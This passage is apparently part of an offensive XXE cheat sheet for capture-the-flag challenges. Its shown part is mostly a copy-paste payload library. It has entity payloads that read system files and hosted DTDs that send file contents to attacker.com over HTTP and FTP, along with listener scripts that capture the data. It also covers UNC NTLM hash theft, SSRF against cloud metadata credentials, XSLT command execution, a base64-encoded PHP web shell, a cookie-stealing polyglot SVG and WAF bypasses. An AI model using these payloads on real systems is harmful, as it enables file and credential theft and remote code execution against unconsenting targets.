<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://atk.com:8000/?d=%file;'>">
%wrap;
%send;
'''
```

```python
# capture incoming
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(s):
        print(s.path)
        s.send_response(200); s.end_headers()
HTTPServer(('0.0.0.0',8000),H).serve_forever()
```

### 18.2 Minimal FTP listener (multi-line exfil)

```python
import socket
s=socket.socket(); s.bind(('0.0.0.0',2121)); s.listen(1)
while True:
  c,a=s.accept(); print(a); c.send(b'220 ok\r\n')
  while True:
    d=c.recv(1024); print(d); 
    if not d: break
    c.send(b'331 ok\r\n')
```

---

## 19. Decision tree (top-down per challenge)

```
Is XML being parsed?
├─ NO  → not XXE (search for XML-adjacent: SVG, DOCX, SAML, RSS upload)
└─ YES → run §1.1 stage 1-4 probes
         ↓
         Stage 3 returns file content? → CLASSIC XXE → grab flag
         Stage 4 hits OOB? → BLIND XXE → §5 hosted-DTD flow
         Both fail?
         ↓
         Try XInclude (§7) — DOCTYPE blocked but XInclude often left on
         Try parameter entities even if simple ENTITY blocked
         Try Content-Type switches (§15.3)
         Try UTF-16 encoding (§15.2)
         Try smuggling via SVG / DOCX / XLSX (§8, §9)
         Try error-based (§4) if stack traces are visible
         Try XSLT injection if app accepts stylesheets (§12)
         Try jar:// / netdoc:// / expect:// / php:// schemes (§3.4–3.7)
         Try Windows UNC for NTLM hash theft (§3.8)
         ↓
         Got read? → look for flag, source code, secrets, JWT keys
         No outbound? → DNS-only exfil; FTP listener (§5.5)
         Flag not in expected place? → XXE-as-SSRF → cloud metadata (§16.5), internal API (§16.6)
         Want RCE? → XSLT (§12), log poisoning (§16.4), PHP file-write (§16.3)
```

---

## 20. Defense → bypass quick map

| Defense                                            | Bypass                                                |
|----------------------------------------------------|-------------------------------------------------------|
| `setFeature("...load-external-dtd",false)` (Java)  | XInclude still on; or use XSLT                        |
| `LIBXML_NOENT=0` (PHP)                              | Param-entity OOB may still fire; PHP ≥8 also has DTD off but XInclude can return |
| `XmlResolver=null` (.NET)                          | Hard to bypass unless old framework                   |
| `defusedxml` (Python)                              | Genuinely safe — pivot to non-defused parser surface  |
| DOCTYPE regex denylist                              | UTF-16 encoding, lowercase variation, XInclude        |
| Block `file://` scheme                              | `netdoc://`, no-scheme `/etc/passwd`, `php://filter`  |
| Block `http://` outbound                            | DNS-only exfil, FTP, LDAP                             |
| Egress firewall blocks all                          | In-band read only; or use error-based                 |
| WAF inspecting body                                 | Chunked transfer, charset switch, gzip POST           |
| SAML signature check before parse                   | Signature wrapping (XSW); usually parser sees DOCTYPE first |

---

## 21. Payload library (copy-paste, organised by goal)

### 21.1 In-band file read (universal)

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```

### 21.2 PHP file-source dump

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">]>
<r>&x;</r>
```

### 21.3 Java JAR contents

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "jar:file:///opt/app.war!/WEB-INF/web.xml">]>
<r>&x;</r>
```

### 21.4 Windows UNC NTLM theft

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "\\\\attacker.com\\share">]>
<r>&x;</r>
```

### 21.5 Blind OOB — hosted DTD

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker.com/x.dtd"> %ext;]>
<r>&send;</r>
```

Hosted `x.dtd`:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker.com:8000/?d=%file;'>">
%wrap;
%send;
```

### 21.6 Blind FTP (multi-line file)

Hosted `x.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'ftp://attacker.com:2121/%file;'>">
%wrap;
%send;
```

### 21.7 Error-based (Java)

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<r/>
```

### 21.8 XInclude (DOCTYPE-denied)

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

### 21.9 SVG XXE (file-upload)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="10" y="40" font-size="16">&xxe;</text>
</svg>
```

### 21.10 SVG OOB (file-upload)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY % ext SYSTEM "http://attacker.com/x.dtd"> %ext;]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="10" y="40">&send;</text>
</svg>
```

### 21.11 SVG + SSRF (cloud metadata)

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/role/" width="500" height="500"/>
</svg>
```

### 21.12 DOCX XXE — `word/document.xml`

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE w:document [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body>
</w:document>
```

### 21.13 XLSX XXE — `xl/sharedStrings.xml`

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE sst [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="1" uniqueCount="1">
  <si><t>&xxe;</t></si>
</sst>
```

### 21.14 SOAP XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser><id>&xxe;</id></getUser>
  </soap:Body>
</soap:Envelope>
```

### 21.15 SAML XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
  <saml:Issuer>&xxe;</saml:Issuer>
  ...
</samlp:Response>
```

### 21.16 XSLT RCE — Xalan (Java)

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
  xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object">
  <xsl:template match="/">
    <xsl:variable name="rt" select="rt:getRuntime()"/>
    <xsl:variable name="p" select="rt:exec($rt,'id')"/>
    <xsl:variable name="is" select="ob:toString($p)"/>
    <xsl:value-of select="$is"/>
  </xsl:template>
</xsl:stylesheet>
```

### 21.17 XSLT RCE — PHP libxslt

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('shell_exec','id')"/>
  </xsl:template>
</xsl:stylesheet>
```

### 21.18 PHP file-write via filter

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/write=convert.base64-decode/resource=/var/www/html/s.php">]>
<r>PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==</r>
```

(That's `<?php system($_GET[0]);?>` base64'd.)

### 21.19 WAF bypass — UTF-16 body

```bash
echo -n '<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>' | iconv -t UTF-16LE > payload.bin

curl -X POST --data-binary @payload.bin \
  -H 'Content-Type: application/xml; charset=utf-16le' \
  https://target.com/api
```

### 21.20 Polyglot SVG (XXE + XSS + SSRF in one upload)

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink"
     xmlns:xi="http://www.w3.org/2001/XInclude">
  <script>fetch('//atk.com/?'+document.cookie)</script>
  <image href="http://169.254.169.254/latest/meta-data/" width="200" height="200"/>
  <text x="10" y="20">&xxe;</text>
  <xi:include parse="text" href="file:///etc/hostname"/>
</svg>
```

---

## 22. Pre-attack recon checklist (every challenge)

1. **Confirm XML is parsed**: send `<a>b</a>` and see if the parser runs.
2. **Identify entry point**: body, file upload, query param (`?xml=...`), header (`SOAPAction`), JSON-with-XML-field.
3. **Identify parser** via §1.3 error fingerprint.
4. **Run §1.1 4-stage ladder** in order.
5. **Test XInclude** (§7) even if DOCTYPE works (sometimes more permissive).
6. **Test alternate file-upload formats** if there's an upload: SVG, DOCX, XLSX, PPTX, ODT, RSS, OPML.
7. **Confirm OOB egress** — DNS, HTTP, FTP — before relying on blind exfil.
8. **Map filesystem** — common paths first (§3.2), then app-specific.
9. **Read app config / source** when found — pivot to JWT key / DB cred / other secrets.
10. **Map internal network** via XXE-as-SSRF — useful when flag isn't on filesystem.

---

## 23. One-request fingerprint spray

A single payload that tries multiple parsers + channels:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY internal "INTERNAL-ENTITY-OK">
  <!ENTITY file SYSTEM "file:///etc/hostname">
  <!ENTITY netdoc SYSTEM "netdoc:///etc/hostname">
  <!ENTITY phpf SYSTEM "php://filter/convert.base64-encode/resource=/etc/hostname">
  <!ENTITY jar SYSTEM "jar:file:///etc/hostname!/x">
  <!ENTITY oob SYSTEM "http://OOB.attacker.com/spray-probe">
  <!ENTITY % par SYSTEM "http://OOB.attacker.com/spray-dtd"> %par;
]>
<root>
  <a>&internal;</a>
  <b>&file;</b>
  <c>&netdoc;</c>
  <d>&phpf;</d>
  <e>&jar;</e>
  <f>&oob;</f>
</root>
```

Read response + Collaborator log + error class. Whichever entity lit up tells you the parser and the channel.

---

## 24. Common gotchas & one-liners

- **PHP 8 / libxml2 ≥2.9** disables external entity loading by default. `LIBXML_NOENT` must be explicitly set by the app. If app uses `simplexml_load_string($body, "SimpleXMLElement", LIBXML_NOENT)` → vuln.
- **Java JAXP** ≥2014 disables externals by default but `DocumentBuilderFactory` *as written by junior devs* often re-enables. Search for `setFeature("...external", true)`.
- **.NET XmlDocument** before 4.5.2 is **wide open**. After: `XmlResolver=null` needed.
- **Python ElementTree** ≥3.7.1 is safe. Older or `lxml` with default config is vulnerable.
- **Go encoding/xml** has no entity processing — XXE basically dead unless app uses 3rd-party parser.
- **Ruby Nokogiri** ≥1.10 defaults to `NONET`. But apps with `Nokogiri::XML(body) { |c| c.dtdload }` are vuln.
- Always test both `<!DOCTYPE root [...]>` and `<!DOCTYPE root SYSTEM "http://atk.com/x.dtd">` — internal subset vs external subset processed differently.
- Many parsers cache DTDs — first request poisons, subsequent requests re-use. Useful for delayed exfil.
- `&#x25;` is `%` literal. Used to escape parameter-entity references inside other parameter entities. Memorize.
- `file://` reads the FIRST line in some parsers. Use base64 filter to get the full file.
- For SVG XXE → ImageMagick conversion, the result is sometimes a PNG with file content as drawn text — view image, OCR the rendered text.
- DOCX/XLSX: `[Content_Types].xml` is critical. Don't break it. Re-zip with `zip -r out.docx .` from the unpacked dir.
- Burp's XML body editor may auto-escape your `<!ENTITY` — set Repeater to "raw" and edit manually.
- Many CDNs strip `Content-Type: application/xml` headers — confirm origin received your CT.
- Collaborator may not get a DNS lookup if the target's resolver is broken. Use both DNS and HTTP for OOB.
- `xmllint --noent --loaddtd payload.xml` locally to validate your payload syntax before sending.
- When a hosted DTD doesn't work (network egress filtered), look for a *system DTD* on the target filesystem (`/usr/share/xml/...`) and reference it locally — `dtd-finder` automates this.
- For SAML, the assertion may also be base64-encoded — decode, modify, re-encode before sending.
- Many "secure" XML configs allow ENTITY but ban parameter entities — try simple `<!ENTITY>` first before assuming you need OOB.
- `Content-Length: 0` + payload in `Transfer-Encoding: chunked` body sometimes slips past WAFs.
- For Java XXE via `XmlMapper` (Jackson-XML), the `XMLInputFactory` must be configured — read source.

---

## 25. Sources / further reading (keep offline)

- **OWASP "XXE Prevention Cheat Sheet"** — defender's view, useful for understanding what's hardened.
- **PortSwigger Web Security Academy — XXE labs** (9 labs, escalating difficulty).
- **HackTricks /pentesting-web/xxe-xee-xml-external-entity**.
- **PayloadsAllTheThings/XXE Injection**.
- **OWASP testing guide — Testing for XML Injection**.
- **PortSwigger / James Kettle — "XXE via Parameter Entities"**.
- **dtd-finder GitHub (GoSecure)** — finding local DTDs.
- **VSecurity research — "XXE via SVG"**.
- **Detectify Labs — "XXE via DOCX"**.
- **Beyond the Edge — "XXE via SAML"**.
- **OneLogin SAML toolkit advisories**.
- **xmlsec-c CVE history**.
- **NCC Group — "Practical XSLT Exploitation"**.
- **PortSwigger Top 10 Web Hacking Techniques** — XXE appears every other year.
- **HackTheBox archives** — search "XXE", "SAML", "SVG upload", "DOCX upload", "blind XXE FTP".
- **Real-World CTF / DiceCTF / SekaiCTF** archives for XXE-chain writeups.
- **PortSwigger blog — "Smashing the State Machine"** — for SOAP/SAML XXE chained with auth.

---

**Print this. Drill the §1.1 4-stage ladder + §19 decision tree until you can fingerprint + plant in <60 sec. Hard XXE = the same parser you already know, behind one more denylist layer. The hosted-DTD param-entity flow (§5) is the universal solvent — memorize it cold.**
